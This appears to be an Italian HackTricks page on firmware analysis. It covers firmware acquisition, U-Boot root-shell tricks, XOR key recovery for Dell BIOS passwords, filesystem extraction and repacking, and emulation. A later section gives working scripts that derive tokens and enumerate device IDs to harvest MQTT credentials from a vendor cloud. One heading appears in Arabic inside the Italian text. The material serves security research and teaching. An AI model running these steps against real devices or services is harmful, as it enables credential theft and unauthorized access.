# <span class="translation-source-anchor" id="firmware-analysis"></span>Analisi del firmware

{{#include ../../banners/hacktricks-training.md}}

Per il passaggio di decrittazione del firmware in una catena di accesso ai servizi DDS/RTPS, consulta [il pivot composto Unitree UPK](../../network-services-pentesting/dds-rtps-security.md#compound-pivots-exposed-by-dds-service-access).

## <span class="translation-source-anchor" id="introduction"></span>**Introduzione**

### <span class="translation-source-anchor" id="related-resources"></span>Risorse correlate

Per acquisire il firmware tramite interfacce hardware esposte, consulta [Dump del firmware tramite console UART](../hardware-hacking/uart.md#dumping-firmware-with-uart-console) e [Dump della memoria flash SPI](../hardware-hacking/spi.md#dumping-firmware-from-eeproms). Per effettuare un'acquisizione UART ripetibile all'avvio, prima di poter accedere alla console, consulta [Alimentazione controllata tramite SCPI e acquisizione con oscilloscopio](../hardware-hacking/uart.md#automating-boot-time-uart-capture-with-scpi).

{{#ref}}
uefi-ifr-nvram-security-setting-patching.md
{{#endref}}

{{#ref}}
synology-encrypted-archive-decryption.md
{{#endref}}

{{#ref}}
../../network-services-pentesting/32100-udp-pentesting-pppp-cs2-p2p-cameras.md
{{#endref}}

{{#ref}}
android-mediatek-secure-boot-bl2_ext-bypass-el3.md
{{#endref}}

{{#ref}}
mediatek-xflash-carbonara-da2-hash-bypass.md
{{#endref}}

Il firmware è un software essenziale che consente ai dispositivi di funzionare correttamente, gestendo e facilitando la comunicazione tra i componenti hardware e il software con cui interagiscono gli utenti. È memorizzato in una memoria permanente, in modo che il dispositivo possa accedere alle istruzioni essenziali fin dal momento dell'accensione, avviando così il sistema operativo. L'analisi e l'eventuale modifica del firmware sono passaggi fondamentali per individuare vulnerabilità di sicurezza.<sup>[[2]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="gathering-information"></span>**Raccolta di informazioni**

La **raccolta di informazioni** è un passaggio iniziale fondamentale per comprendere la composizione di un dispositivo e le tecnologie che utilizza. Questo processo prevede la raccolta di dati su:

- L'architettura della CPU e il sistema operativo utilizzato
- Le specifiche del bootloader
- La disposizione dell'hardware e le schede tecniche
- Le metriche della base di codice e le posizioni del codice sorgente
- Le librerie esterne e i tipi di licenza
- La cronologia degli aggiornamenti e le certificazioni normative
- I diagrammi di architettura e dei flussi
- Le valutazioni di sicurezza e le vulnerabilità individuate

A questo scopo, gli strumenti di **open-source intelligence (OSINT)** sono preziosi, così come l'analisi di qualsiasi componente software open source disponibile tramite processi di revisione manuali e automatizzati. Strumenti come [Coverity Scan](https://scan.coverity.com) e [LGTM di Semmle](https://lgtm.com/#explore) offrono analisi statica gratuite che possono essere utilizzate per individuare potenziali problemi.

## <span class="translation-source-anchor" id="acquiring-the-firmware"></span>**Acquisizione del firmware**

È possibile ottenere il firmware in diversi modi, ciascuno con un diverso livello di complessità:

- **Direttamente** dalla fonte (sviluppatori, produttori)
- **Compilandolo** seguendo le istruzioni fornite
- **Download** dai siti di supporto ufficiali
- Utilizzare query **Google dork** per trovare file firmware ospitati online
- Accedere direttamente allo **storage cloud** con strumenti come [S3Scanner](https://github.com/sa7mon/S3Scanner)
- Intercettare gli **aggiornamenti** con tecniche man-in-the-middle
- **Estrarre** il firmware dal dispositivo tramite connessioni come **UART**, [**JTAG**](../hardware-hacking/jtag.md#halting-the-cpu-and-dumping-memoryflash) o **PICit**
- **Intercettare** le richieste di aggiornamento nelle comunicazioni del dispositivo
- Individuare e utilizzare **endpoint di aggiornamento hardcoded**
- **Effettuare un dump** dal bootloader o dalla rete
- **Rimuovere e leggere** il chip di memoria, quando ogni altra soluzione fallisce, utilizzando gli strumenti hardware adeguati

### <span class="translation-source-anchor" id="uart-only-logs-force-a-root-shell-via-u-boot-env-in-flash"></span>Log solo UART: forzare una shell root tramite l'ambiente U-Boot nella flash

Se l'RX UART viene ignorato (solo log), è comunque possibile forzare una shell init **modificando offline il blob dell'ambiente U-Boot** :<sup>[[6]](#references)</sup>

1. Eseguire il dump della memoria flash SPI con una clip SOIC-8 e un programmatore (3,3 V):
   ```bash
   flashrom -p ch341a_spi -r flash.bin
   ```
2. Individuare la partizione dell'ambiente U-Boot, modificare `bootargs` per includere `init=/bin/sh` e **ricalcolare il CRC32 dell'ambiente U-Boot** per il blob.
3. Riscrivere solo la partizione dell'ambiente e riavviare: dovrebbe apparire una shell su UART.

È utile sui dispositivi embedded in cui la shell del bootloader è disabilitata, ma la partizione dell'ambiente è scrivibile tramite accesso esterno alla memoria flash.

### <span class="translation-source-anchor" id="disclosing-protected-code-through-a-firewall-copy-task"></span>Divulgazione di codice protetto tramite un'attività di copia del Firewall

Alcuni MCU consentono al codice applicativo non protetto di chiamare un gateway della regione protetta, anziché leggere direttamente la Flash protetta. Dopo aver ottenuto l'esecuzione di codice applicativo, esaminare ogni attività del gateway come una primitiva di trasferimento della memoria distinta. Nel caso di Cypherock X1, il call gate del Firewall di STM32L4 accettava un'attività, un puntatore `data` esterno, una lunghezza e un `address` protetto. Un'attività di scrittura non riusciva a rifiutare un puntatore sorgente `data` all'interno del codice Firewall. Il chiamante non poteva leggere direttamente quel codice, ma il gateway stesso poteva copiarlo in una memoria non volatile protetta, accessibile tramite un'attività di lettura consentita.<sup>[[15]](#references)</sup>

Per riprodurre questo tipo di divulgazione, individuare una pagina di memoria protetta scrivibile con un'attività di lettura corrispondente, impostare la sorgente di scrittura su indirizzi successivi del codice protetto e leggere i byte copiati. Prima di ripetere le scritture, verificare il supporto di memorizzazione: in questo caso era una Flash, quindi occorreva cancellare una pagina prima di riutilizzarla. I ricercatori hanno utilizzato una routine che cancellava e ripristinava i contenuti validi del Secure Data Storage, quindi vi copiava il codice nello spazio libero rimanente, anziché sovrascrivere i dati del wallet. Questo richiede l'esecuzione di codice sull'MCU e un call gate raggiungibile; non è un bypass di lettura diretta da un host non autenticato.<sup>[[15]](#references)</sup>

Il codice recuperato può rivelare [lacune nella fiducia negli aggiornamenti del firmware e nell'integrità dell'avvio](firmware-integrity.md#fragmented-update-state-and-writable-integrity-metadata).<sup>[[15]](#references)</sup>

## <span class="translation-source-anchor" id="analyzing-the-firmware"></span>Analisi del firmware

Ora che **hai il firmware**, devi estrarne informazioni per capire come trattarlo. Ecco alcuni strumenti che puoi usare:

```bash
file <bin>
strings -n8 <bin>
strings -tx <bin> #print offsets in hex
hexdump -C -n 512 <bin> > hexdump.out
hexdump -C <bin> | head # might find signatures in header
fdisk -lu <bin> #lists a drives partition and filesystems if multiple
```

Se questi strumenti non restituiscono molti risultati, controlla l'**entropia** dell'immagine con `binwalk -E <bin>`: se è bassa, probabilmente non è crittografata. Se è alta, probabilmente è crittografata (o compressa in qualche modo).

Inoltre, puoi usare questi strumenti per estrarre i **file incorporati nel firmware**:


{{#ref}}
../../generic-methodologies-and-resources/basic-forensic-methodology/partitions-file-systems-carving/file-data-carving-recovery-tools.md
{{#endref}}

Oppure usa [**binvis.io**](https://binvis.io/#/) ([codice](https://code.google.com/archive/p/binvis/)) per ispezionare il file.

### <span class="translation-source-anchor" id="raw-display-assets-in-external-flash"></span>Risorse grafiche grezze nella memoria flash esterna

Un dump SPI esterno non corrisponde necessariamente al firmware eseguibile dell'MCU. Per un dispositivo basato su Cortex-M, confronta l'inizio di ogni possibile regione di codice con la mappa di memoria del dispositivo: una normale tabella dei vettori inizia con un puntatore allo stack SRAM plausibile e un indirizzo del gestore di reset nella memoria eseguibile. La sola assenza di una tabella dei vettori all'offset zero non dimostra che l'intero chip sia privo di codice; esamina anche altri offset e la configurazione di avvio. Se `binwalk` non rileva alcun contenitore, esamina i byte grezzi e correla gli indirizzi di lettura della flash ricavati da un [acquisizione SPI decodificata](../hardware-hacking/spi.md#reconstructing-spi-flash-reads-with-a-logic-analyzer) con le azioni che caricano nuove schermate.<sup>[[14]](#references)</sup>

Per una regione contenente risorse grafiche, prova diversi formati pixel e dimensioni invece di presumere che siano PNG/JPEG. Il dispositivo citato usava frame **RGB565 little-endian da 80×160** : con due byte per pixel, un frame occupa **25.600 byte** (25 KiB), non 24 kilobit. Un indirizzo di lettura della flash decodificato ha permesso di individuare l'offset della risorsa grafica; il ricercatore ha convertito un'immagine preparata con `ffmpeg -i bubo.jpg -pix_fmt rgb565le test.rgb`, sostituito nel dump originale la risorsa delle stesse dimensioni, l'ha scritta con `flashrom -p linux_spi:dev=/dev/spidev0.0 -w flashme.bin` e ha verificato la nuova immagine sul display. Questo dimostra che le *risorse grafiche esterne del display* sono modificabili, non che sia possibile estrarre o riscrivere il firmware interno dell'MCU. Conserva il dump originale e verifica dimensioni, ordine dei byte, offset e lunghezza della sostituzione prima di qualsiasi scrittura.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="differential-flash-analysis-and-recoverable-xor-secret-stores"></span>Analisi differenziale della flash e archivi di segreti XOR recuperabili

Quando il formato di archiviazione di un'impostazione del firmware non è documentato, acquisisci prima diverse letture della flash corrispondenti, modifica **una sola** impostazione, acquisisci di nuovo l'intero chip e confronta gli offset. Ripetere l'esperimento con valori controllati permette di distinguere l'impostazione dai contatori e dai metadati di scrittura; variazioni a nuovi offset anziché sul posto indicano un archivio append-only o strutturato come un log. Conserva le voci eliminate o contrassegnate come cancellate, perché i relativi byte del payload potrebbero essere ancora recuperabili.<sup>[[12]](#references)[[13]](#references)</sup>

```bash
sha256sum baseline-1.bin baseline-2.bin baseline-3.bin
cmp -l baseline-1.bin changed.bin
```

Dopo aver individuato la regione, estrai i moduli del firmware con strumenti come `binwalk` e analizza in Ghidra, con tecniche di reverse engineering, il codice di scrittura e validazione. Verifica nel codice i confini dei campi, il padding, l'indicizzazione delle chiavi e la derivazione delle chiavi, invece di dedurre lo schema basandoti solo sui pattern del testo cifrato.<sup>[[12]](#references)</sup>

#### <span class="translation-source-anchor" id="recover-keys-from-encrypted-zero-padding"></span>Recuperare le chiavi dal padding a zero cifrato

Come descritto in [crittografia basata su XOR](../../crypto/symmetric/#xor-based-encryption), il testo in chiaro noto rivela i byte del flusso di chiavi alle stesse posizioni. Un campo di dimensione fissa è particolarmente esposto quando il padding composto da zeri copre tutti gli indici di una chiave XOR ripetuta: il padding cifrato rivela direttamente quei byte della chiave, perché `0x00 XOR key_byte = key_byte`. Se è coperto ogni indice della chiave, ricostruisci la chiave dalla coda del testo cifrato e decifra i byte contenenti dati.<sup>[[12]](#references)</sup>

Il formato vulnerabile delle password BIOS DVAR di Dell ne è un esempio concreto: il byte `0` di un campo da 32 byte è in testo in chiaro, mentre i byte `1..31` usano una chiave ripetuta di 20 byte.<sup>[[12]](#references)</sup>

```text
stored[0] = password[0]
stored[i] = password[i] XOR key[(i - 1) mod 20]  # i = 1..31
```

Per una password di lunghezza `L`, le posizioni `L..31` erano a zero prima dell'XOR. Quando `L <= 12`, tali posizioni coprono tutti gli indici della chiave, consentendo di recuperare la chiave completa e la password senza forza bruta:<sup>[[12]](#references)</sup>

```text
key[(i - 1) mod 20] = stored[i]                  # padding positions
password[i] = stored[i] XOR key[(i - 1) mod 20] # populated positions
```

#### <span class="translation-source-anchor" id="lift-keys-from-historical-records"></span>Ricavare le chiavi dai record storici

Non analizzare ogni record in modo indipendente. La chiave DVAR è derivata approssimativamente come `modified_md5(device_seed || variable_GUID || password[0])`: il seed del dispositivo e il GUID sono fissi e l'unico input dipendente dalla password è il primo byte in chiaro. Questo limita a 256 il numero di chiavi per dispositivo e fa sì che i record che iniziano con lo stesso byte condividano una chiave. Raggruppa i record attivi ed eliminati in base a quel byte: un breve record storico può rivelare l'intera chiave tramite il padding e decifrare un record attuale più lungo, il cui padding non è sufficiente. La rotazione delle password può quindi aumentare l'esposizione quando il testo cifrato precedente viene contrassegnato come eliminato anziché cancellato.<sup>[[12]](#references)</sup>

Lo strumento [`dellpwn`](https://github.com/R3n5k1/dellpwn) individua DVAR, convalida i record candidati, recupera le password e può mostrare i byte grezzi memorizzati/della chiave. Compilalo da un checkout ed esegui la scansione di un'immagine flash verificata come segue:<sup>[[13]](#references)</sup>

```bash
cargo install --path .
dellpwn scan dump.bin --raw
dellpwn scan dump.bin --partial  # include uncertain recoveries
```

Per i parser personalizzati, rifiuta i falsi positivi usando la struttura dei record, i vincoli sui caratteri stampabili, i controlli del padding a zero, l'entropia della chiave e la coerenza nei punti in cui la chiave ricomincia. Se i dump ripetuti mostrano sporadiche alterazioni di bit per scrittura, enumera le maschere osservate e ordina le correzioni in base a questi vincoli, ma segnala i caratteri ambigui invece di presentare un risultato euristico come recupero esatto.<sup>[[12]](#references)</sup>

I verificatori di password dovrebbero memorizzare un hash unidirezionale iterato e dotato di salt, invece di testo cifrato reversibile; gli archivi strutturati a log dovrebbero rimuovere in modo sicuro i dati segreti sostituiti.<sup>[[12]](#references)</sup>

### <span class="translation-source-anchor" id="getting-the-filesystem"></span>Ottenere il filesystem

Con gli strumenti commentati in precedenza, come `binwalk -ev <bin>`, dovresti essere riuscito a **estrarre il filesystem**.\
Di solito Binwalk lo estrae in una **cartella denominata in base al tipo di filesystem**, che in genere è uno dei seguenti: squashfs, ubifs, romfs, rootfs, jffs2, yaffs2, cramfs, initramfs.

#### <span class="translation-source-anchor" id="manual-filesystem-extraction"></span>Estrazione manuale del filesystem

A volte binwalk **non ha la sequenza magica del filesystem tra le proprie firme**. In questi casi, usa binwalk per **individuare l'offset del filesystem ed estrarre il filesystem compresso** dal file binario, quindi **estrai manualmente** il filesystem in base al suo tipo seguendo i passaggi riportati di seguito.

```
$ binwalk DIR850L_REVB.bin

DECIMAL HEXADECIMAL DESCRIPTION
----------------------------------------------------------------------------- ---

0 0x0 DLOB firmware header, boot partition: """"dev=/dev/mtdblock/1""""
10380 0x288C LZMA compressed data, properties: 0x5D, dictionary size: 8388608 bytes, uncompressed size: 5213748 bytes
1704052 0x1A0074 PackImg section delimiter tag, little endian size: 32256 bytes; big endian size: 8257536 bytes
1704084 0x1A0094 Squashfs filesystem, little endian, version 4.0, compression:lzma, size: 8256900 bytes, 2688 inodes, blocksize: 131072 bytes, created: 2016-07-12 02:28:41
```

Esegui il seguente **comando dd** per estrarre il filesystem Squashfs.

```
$ dd if=DIR850L_REVB.bin bs=1 skip=1704084 of=dir.squashfs

8257536+0 records in

8257536+0 records out

8257536 bytes (8.3 MB, 7.9 MiB) copied, 12.5777 s, 657 kB/s
```

In alternativa, è possibile eseguire anche il seguente comando.

`$ dd if=DIR850L_REVB.bin bs=1 skip=$((0x1A0094)) of=dir.squashfs`

- Per squashfs (usato nell'esempio precedente)

`$ unsquashfs dir.squashfs`

Al termine, i file si troveranno nella directory "`squashfs-root`".

- File di archivio CPIO

`$ cpio -ivd --no-absolute-filenames -F <bin>`

- Per i filesystem jffs2

`$ jefferson rootfsfile.jffs2`

- Per i filesystem UBIFS con flash NAND

`$ ubireader_extract_images -u UBI -s <start_offset> <bin>`

`$ ubidump.py <bin>`

### <span class="translation-source-anchor" id="repacking-a-squashfs-rootfs-inside-a-raw-flash-image"></span>Reimballare un rootfs SquashFS all’interno di un’immagine flash raw

Per modificare un filesystem root SquashFS in un dump flash raw, ricava l’inizio e la lunghezza della partizione dalla tabella delle partizioni del dispositivo, quindi estrai solo quella regione. Nel dump documentato da 128 MiB del Contra Pocket Player, il rootfs inizia al LBA 32768 e occupa 133120 settori da 512 byte (65 MiB). Ricostruiscilo usando la compressione gzip originale e una dimensione dei blocchi di 131072 byte. Verifica che il risultato rientri nella partizione prima di scriverlo in una copia del dump completo. La scrittura finale tramite RockUSB dipende dal dispositivo; questa procedura non aggira i controlli della firma del firmware sugli altri dispositivi.<sup>[[20]](#references)</sup>

```bash
dd if=nand_dump.bin of=rootfs.squashfs bs=512 skip=32768 count=133120
unsquashfs -d rootfs/ rootfs.squashfs
# Edit the extracted rootfs, then rebuild it.
mksquashfs rootfs/ rootfs_new.squashfs -comp gzip -b 131072 -noappend -no-xattrs
test "$(stat -c%s rootfs_new.squashfs)" -le 68157440 || exit 1
cp nand_dump.bin nand_modded.bin
dd if=rootfs_new.squashfs of=nand_modded.bin bs=512 seek=32768 conv=notrunc
sudo rkflashtool w 0 262144 < nand_modded.bin
```

Per l’estrazione e il reimballaggio, usa un filesystem che distingue tra maiuscole e minuscole. Questo rootfs contiene i link simbolici sia `libMali.so` sia `libmali.so`. Su un volume macOS che non distingue tra maiuscole e minuscole, `unsquashfs` non può crearli entrambi; il link mancante può impedire l’avvio di RetroArch dopo il reflashing. Verifica che entrambi i link siano stati mantenuti durante l’estrazione prima di ricostruire l’immagine.<sup>[[20]](#references)</sup>

Per interpretare la tabella delle partizioni, consulta [GPT](../../generic-methodologies-and-resources/basic-forensic-methodology/partitions-file-systems-carving/#gpt-guid-partition-table). Per informazioni sulla verifica delle firme, consulta [Integrità del firmware](firmware-integrity.md).

### <span class="translation-source-anchor" id="reconstructing-split-embedded-root-filesystems"></span>Ricostruire filesystem root embedded suddivisi

Se un dump raw di eMMC/SSD contiene un'intestazione di filesystem valida, ma gli offset dei metadati si estendono oltre i limiti nominali della partizione, non classificarlo subito come corrotto. Il codice di avvio embedded può assemblare il dispositivo root effettivo da più intervalli fisici con Device Mapper, quindi estrarre una singola partizione GPT produce soltanto il primo segmento.<sup>[[9]](#references)</sup>

#### <span class="translation-source-anchor" id="triage-the-complete-media-image"></span>Esaminare l'intera immagine del supporto

Per prima cosa, verifica che l'acquisizione sia terminata, che le dimensioni siano stabili e che nessun processo abbia ancora l'immagine aperta in scrittura. Se il nome del file codifica un indirizzo iniziale/finale, confronta quell'intervallo con il numero effettivo di byte. Ripristina la GPT in modalità di sola lettura e associa solo l'intervallo necessario; **non** eseguire `vgchange -ay` su un volume fisico non attendibile dalla workstation, poiché sono possibili conflitti tra gruppi di volumi e scritture involontarie.<sup>[[9]](#references)</sup>

```bash
stat -c '%s bytes' firmware.bin
lsof -- firmware.bin
fdisk -l firmware.bin
parted firmware.bin unit B print

# Inspect one partition without copying it
sudo losetup --find --show --read-only \
  --offset "$PART_OFF" --sizelimit "$PART_LEN" firmware.bin
```

Preferisci una VM sacrificabile quando la logica di init originale o uno stack LVM deve accedere all'intera immagine. I log di avvio storici provenienti da una partizione di avvio standard sono particolarmente utili: il bootloader potrebbe aver registrato gli offset del contenitore proprietario, le lunghezze dei componenti, la selezione dello slot, le regole di allineamento e la verifica della firma. Usa questi valori per estrarre una command line/kernel/initramfs embedded, quindi convalida ogni output separatamente con `file`, i magic byte e `binwalk`; leggere fino alla fine del contenitore può aggiungere accidentalmente al kernel un initrd, un oggetto ACPI, o una firma.<sup>[[9]](#references)</sup>

#### <span class="translation-source-anchor" id="recover-the-boot-time-block-map"></span>Ripristinare la mappa dei blocchi all'avvio

Estrai l'initramfs del kernel ed esegui il reverse engineering di `/init` e di eventuali librerie di archiviazione. In [Strumenti e metodi di base per il reverse engineering](../../reversing/reversing-tools-basic-methods/), segui i riferimenti alle stringhe `/proc/cmdline`, `/dev/mapper/`, `dmsetup`, `BLKGETSIZE64` e ai percorsi delle partizioni; quindi traccia il codice che seleziona lo slot A/B attivo e crea la tabella. Punti di partenza utili in radare2 sono `r2 -A init`, `afl`, `pdf @ main` e `pdf @ fcn.xxxxx`.<sup>[[9]](#references)</sup>

Il target linear mappa intervalli consecutivi di un dispositivo virtuale su intervalli di uno o più dispositivi sottostanti. Una tabella recuperata con due segmenti ha comunemente questa forma (tutte le posizioni e le lunghezze sono espresse in settori da 512 byte):<sup>[[9]](#references)[[10]](#references)</sup>

```text
0              <seg1_sectors> linear /dev/mmcblk0p2 0
<seg1_sectors> <seg2_sectors> linear /dev/mmcblk0p4 <tail_start>
```

Riproduci esattamente l'aritmetica del codice macchina, inclusi la larghezza degli interi, gli shift e le conversioni di unità. Per esempio, l'espressione seguente arrotonda per difetto una dimensione in byte al limite di 4 KiB e solo dopo la converte in settori da 512 byte; sostituirla con `p4_bytes // 512` sposta la parte finale selezionata di `p4_bytes % 4096` ogni volta che la partizione non è allineata a una pagina.<sup>[[9]](#references)</sup>

```python
p4_sectors = (p4_bytes >> 12) << 3
effective_bytes = p4_sectors * 512
tail_start = effective_bytes - tail_distance
```

Ricostruisci un'immagine di analisi piatta copiando gli intervalli nell'ordine della tabella, usando blocchi di dimensione limitata invece di caricare in memoria l'intero dump del supporto. In questo modo si evita anche di creare dispositivi mapper sul sistema host. Mantieni gli offset ricavati dalla GPT, i conteggi di settori invertiti e la lunghezza dell'output risultante come asserzioni separate.<sup>[[9]](#references)</sup>

#### <span class="translation-source-anchor" id="distinguish-corruption-from-a-constant-reconstruction-error"></span>Distinguere la corruzione da un errore costante di ricostruzione

Per SquashFS, controlla il magic `hsqs` e decodifica il campo little-endian a 64 bit `bytes_used` all'offset 40 del superblocco prima di eseguire `unsquashfs`. Se l'estrazione non riesce in diverse strutture non correlate, cerca in un'ampia finestra attorno alle posizioni previste e richiedi candidati strutturali solidi: un blocco di metadati decomprimibile, diverse voci di directory valide consecutive, campi inode plausibili, un inode root coerente con il conteggio degli inode oppure una struttura di metadati d'integrità valida. Un solo magic match non è sufficiente.<sup>[[9]](#references)</sup>

```python
import struct

with open("rootfs.img", "rb") as f:
    sb = f.read(96)
assert sb[:4] == b"hsqs"
bytes_used = struct.unpack_from("<Q", sb, 40)[0]
nominal_end = (bytes_used + 4095) & ~4095
print(hex(bytes_used), hex(nominal_end))
```

Quando lo stesso delta con segno rende valide strutture indipendenti — per esempio, i metadati di una directory e un record verity — la causa probabile è un errore sistematico nell’inizio del segmento, non la mancanza di byte. Tornate all’aritmetica invertita e cercate resti scartati, problemi di segno, overflow o arrotondamenti a settori/pagine prima di tentare il recupero di elementi orfani o di modificare i metadati del filesystem.<sup>[[9]](#references)</sup>

Infine, mantenete distinti i confini di protezione: i volumi LUKS sigillati al TPM proteggono la riservatezza dei dati, mentre una mappatura dm-verity firmata protegge l’integrità del filesystem root. Un TPM software non recupera una chiave sigillata al TPM fisico originale, e avviare uno SquashFS modificato tramite un init di sola ricerca che omette la verifica verity non falsifica la sua firma né aggira dm-verity.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="analyzing-firmware"></span>Analisi del firmware

Una volta ottenuto il firmware, è essenziale esaminarlo per comprenderne la struttura e individuare potenziali vulnerabilità. Questo processo prevede l’uso di vari strumenti per analizzare ed estrarre dati utili dall’immagine del firmware.

### <span class="translation-source-anchor" id="initial-analysis-tools"></span>Strumenti per l’analisi iniziale

Per altri strumenti e letture sull’analisi del firmware, consultate la [sezione firmware di Third-Party Tools and Resources](../../generic-methodologies-and-resources/third-party-tools-and-resources.md#firmware).

Sono disponibili una serie di comandi per l’ispezione iniziale del file binario (indicato come `<bin>`). Questi comandi aiutano a identificare i tipi di file, estrarre stringhe, analizzare dati binari e comprendere i dettagli delle partizioni e dei filesystem:

```bash
file <bin>
strings -n8 <bin>
strings -tx <bin> #prints offsets in hexadecimal
hexdump -C -n 512 <bin> > hexdump.out
hexdump -C <bin> | head #useful for finding signatures in the header
fdisk -lu <bin> #lists partitions and filesystems, if there are multiple
```

Per valutare lo stato di cifratura dell’immagine, si controlla l’**entropia** con `binwalk -E <bin>`. Una bassa entropia suggerisce l’assenza di cifratura, mentre un’alta entropia indica una possibile cifratura o compressione.

Per estrarre i **file incorporati**, si consigliano strumenti e risorse come la documentazione **file-data-carving-recovery-tools** e **binvis.io** per l’ispezione dei file.

### <span class="translation-source-anchor" id="extracting-the-filesystem"></span>Estrazione del filesystem

Con `binwalk -ev <bin>`, di solito è possibile estrarre il filesystem, spesso in una directory il cui nome corrisponde al tipo di filesystem (ad es. squashfs, ubifs). Tuttavia, quando **binwalk** non riesce a riconoscere il tipo di filesystem a causa dell’assenza dei byte magic, è necessario procedere all’estrazione manualmente. Si usa `binwalk` per individuare l’offset del filesystem, quindi si impiega il comando `dd` per estrarlo:

```bash
$ binwalk DIR850L_REVB.bin

$ dd if=DIR850L_REVB.bin bs=1 skip=1704084 of=dir.squashfs
```

Successivamente, a seconda del tipo di filesystem (ad es. squashfs, cpio, jffs2, ubifs), si usano comandi diversi per estrarne manualmente i contenuti.

### <span class="translation-source-anchor" id="filesystem-analysis"></span>Analisi del filesystem

Una volta estratto il filesystem, inizia la ricerca di falle di sicurezza. Si presta attenzione a demoni di rete non sicuri, credenziali codificate in modo permanente, endpoint API, funzionalità dei server di aggiornamento, codice non compilato, script di avvio e binari compilati da analizzare offline.

Tra le **posizioni chiave** e gli **elementi** da esaminare figurano:

- **etc/shadow** e **etc/passwd** per le credenziali utente
- Certificati e chiavi SSL in **etc/ssl**
- File di configurazione e script, per individuare potenziali vulnerabilità
- Binari incorporati da sottoporre a ulteriori analisi
- Server web e binari comuni dei dispositivi IoT

Diversi strumenti aiutano a individuare informazioni sensibili e vulnerabilità nel filesystem:

- [**LinPEAS**](https://github.com/carlospolop/PEASS-ng) e [**Firmwalker**](https://github.com/craigz28/firmwalker) per cercare informazioni sensibili
- [**The Firmware Analysis and Comparison Tool (FACT)**](https://github.com/fkie-cad/FACT_core) per un’analisi completa del firmware
- [**FwAnalyzer**](https://github.com/cruise-automation/fwanalyzer), [**ByteSweep**](https://gitlab.com/bytesweep/bytesweep), [**ByteSweep-go**](https://gitlab.com/bytesweep/bytesweep-go), e [**EMBA**](https://github.com/e-m-b-a/emba) per l’analisi statica e dinamica

### <span class="translation-source-anchor" id="security-checks-on-compiled-binaries"></span>Controlli di sicurezza sui binari compilati

Sia il codice sorgente che i binari compilati presenti nel filesystem devono essere esaminati per individuare vulnerabilità. Strumenti come **checksec.sh** per i binari Unix e **PESecurity** per quelli Windows aiutano a identificare i binari non protetti che potrebbero essere sfruttati.

## <span class="translation-source-anchor" id="harvesting-cloud-config-and-mqtt-credentials-via-derived-url-tokens"></span>Raccolta della configurazione cloud e delle credenziali MQTT tramite token URL derivati

Molti hub IoT recuperano la configurazione specifica di ciascun dispositivo da un endpoint cloud simile a:<sup>[[5]](#references)</sup>

- `https://<api-host>/pf/<deviceId>/<token>`

Durante l’analisi del firmware potresti scoprire che `<token>` viene derivato localmente dall’ID del dispositivo usando un segreto hardcoded, ad esempio:

- token = MD5( deviceId || STATIC_KEY ) e rappresentato in esadecimale maiuscolo

Questo progetto consente a chiunque conosca un deviceId e lo STATIC_KEY di ricostruire l’URL e recuperare la configurazione cloud, che spesso rivela credenziali MQTT in testo non crittografato e prefissi di topic.

سير عمل عملي:

1) Estrai deviceId dai log di avvio UART

- Collega un adattatore UART da 3,3 V (TX/RX/GND) e acquisisci i log:

```bash
picocom -b 115200 /dev/ttyUSB0
```

- Cerca le righe che mostrano il modello dell’URL di configurazione cloud e l’indirizzo del broker, ad esempio:

```
Online Config URL https://api.vendor.tld/pf/<deviceId>/<token>
MQTT: mqtt://mq-gw.vendor.tld:8001
```

2) Recupera STATIC_KEY e l’algoritmo del token dal firmware

- Carica i binari in Ghidra/radare2 e cerca il percorso di configurazione ("/pf/") o l’uso di MD5.
- Conferma l’algoritmo (ad es. MD5(deviceId||STATIC_KEY)).
- Deriva il token in Bash e converti il digest in maiuscolo:

```bash
DEVICE_ID="d88b00112233"
STATIC_KEY="cf50deadbeefcafebabe"
printf "%s" "${DEVICE_ID}${STATIC_KEY}" | md5sum | awk '{print toupper($1)}'
```

3) Raccogli la configurazione cloud e le credenziali MQTT

- Componi l’URL e recupera il JSON con curl; analizzalo con jq per estrarre i segreti:

```bash
API_HOST="https://api.vendor.tld"
TOKEN=$(printf "%s" "${DEVICE_ID}${STATIC_KEY}" | md5sum | awk '{print toupper($1)}')
curl -sS "$API_HOST/pf/${DEVICE_ID}/${TOKEN}" | jq .
# Fields often include: mqtt host/port, clientId, username, password, topic prefix (tpkfix)
```

4) Sfrutta MQTT in testo non crittografato e ACL deboli sui topic (se presenti)

- Usa le credenziali recuperate per iscriverti agli argomenti di manutenzione e cercare eventi sensibili:

```bash
mosquitto_sub -h <broker> -p <port> -V mqttv311 \
  -i <client_id> -u <username> -P <password> \
  -t "<topic_prefix>/<deviceId>/admin" -v
```

5) Enumera gli ID prevedibili dei dispositivi (su larga scala, con autorizzazione)

- Molti ecosistemi incorporano byte OUI del produttore, del prodotto e del tipo, seguiti da un suffisso sequenziale.
- Puoi provare gli ID candidati, ricavare i token e recuperare le configurazioni a livello di codice:

```bash
API_HOST="https://api.vendor.tld"; STATIC_KEY="cf50deadbeef"; PREFIX="d88b1603" # OUI+type
for SUF in $(seq -w 000000 0000FF); do
  DEVICE_ID="${PREFIX}${SUF}"
  TOKEN=$(printf "%s" "${DEVICE_ID}${STATIC_KEY}" | md5sum | awk '{print toupper($1)}')
  curl -fsS "$API_HOST/pf/${DEVICE_ID}/${TOKEN}" | jq -r '.mqtt.username,.mqtt.password' | sed "/null/d" && echo "$DEVICE_ID"
done
```

Note
- Ottieni sempre un'autorizzazione esplicita prima di tentare un'enumerazione di massa.
- Quando possibile, preferisci l'emulazione o l'analisi statica per recuperare i segreti senza modificare l'hardware bersaglio.


Il processo di emulazione del firmware consente l'**analisi dinamica** del funzionamento di un dispositivo o di un singolo programma. Questo approccio può presentare difficoltà dovute alle dipendenze dall'hardware o dall'architettura, ma trasferire il file system root o specifici binari su un dispositivo con architettura e ordine dei byte corrispondenti, come un Raspberry Pi, o su una macchina virtuale preconfigurata, può agevolare ulteriori test.

### <span class="translation-source-anchor" id="emulating-individual-binaries"></span>Emulazione di singoli binari

Per esaminare singoli programmi, è fondamentale identificare l'ordine dei byte e l'architettura della CPU del programma.

#### <span class="translation-source-anchor" id="example-with-mips-architecture"></span>Esempio con architettura MIPS

Per emulare un binario per architettura MIPS, si può usare il comando:

```bash
file ./squashfs-root/bin/busybox
```

E per installare gli strumenti di emulazione necessari:

```bash
sudo apt-get install qemu qemu-user qemu-user-static qemu-system-arm qemu-system-mips qemu-system-x86 qemu-utils
```

Per MIPS (big-endian) si usa `qemu-mips`, mentre per i binari little-endian si può usare `qemu-mipsel`.

